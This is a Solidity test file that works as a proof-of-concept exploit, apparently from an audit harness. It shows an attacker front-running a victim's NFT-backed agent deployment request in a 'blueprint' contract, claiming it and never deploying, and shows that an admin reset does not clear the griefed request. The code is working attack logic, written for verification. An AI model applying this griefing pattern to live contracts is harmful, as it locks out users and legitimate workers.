// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_213_L12_r1 is ExhibitHarness {
    function _deployWorker(bytes32 requestID) private view returns (address) {
        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        return worker;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xBAD);
        address legitWorker = address(0xCAFE);
        uint256 tokenIdBefore = 1;
        uint256 tokenIdTarget = 2;

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, tokenIdBefore);
        nft.mint(victim, tokenIdTarget);

        // Baseline: a legitimate worker can claim an unclaimed request.
        bytes32 projectBefore = keccak256("projectBefore");
        vm.prank(victim);
        bytes32 reqBefore = blueprint.createAgentWithNFT(
            projectBefore, "proposalBefore", address(0), "server", tokenIdBefore
        );

        vm.prank(legitWorker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectBefore, reqBefore)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        // Victim creates the target agent request.
        bytes32 projectTarget = keccak256("projectTarget");
        vm.prank(victim);
        bytes32 reqTarget = blueprint.createAgentWithNFT(
            projectTarget, "proposalTarget", address(0), "server", tokenIdTarget
        );

        // Attacker claims the request and never deploys.
        vm.prank(attacker);
        bool claimed = blueprint.submitDeploymentRequest(projectTarget, reqTarget);
        assertTrue(claimed, "attacker could not claim request");
        assertEq(_deployWorker(reqTarget), attacker, "attacker is not recorded as worker");

        // Same legitimate operation now fails for the legitimate worker.
        vm.prank(legitWorker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectTarget, reqTarget)
        );
        assertFalse(okAfter, "legit worker still could claim after attack");

        // Admin remediation: reset the victim's NFT token status.
        blueprint.resetAgentCreationStatus(victim, tokenIdTarget);

        // The original griefed request is not cleared by the admin reset.
        assertEq(_deployWorker(reqTarget), attacker, "original request was cleared");

        // Victim can create a fresh agent request with the same tokenId after reset.
        bytes32 projectRetry = keccak256("projectRetry");
        vm.prank(victim);
        bytes32 reqRetry = blueprint.createAgentWithNFT(
            projectRetry, "proposalRetry", address(0), "server", tokenIdTarget
        );
        assertTrue(reqRetry != bytes32(0), "victim could not retry after admin reset");
    }
}
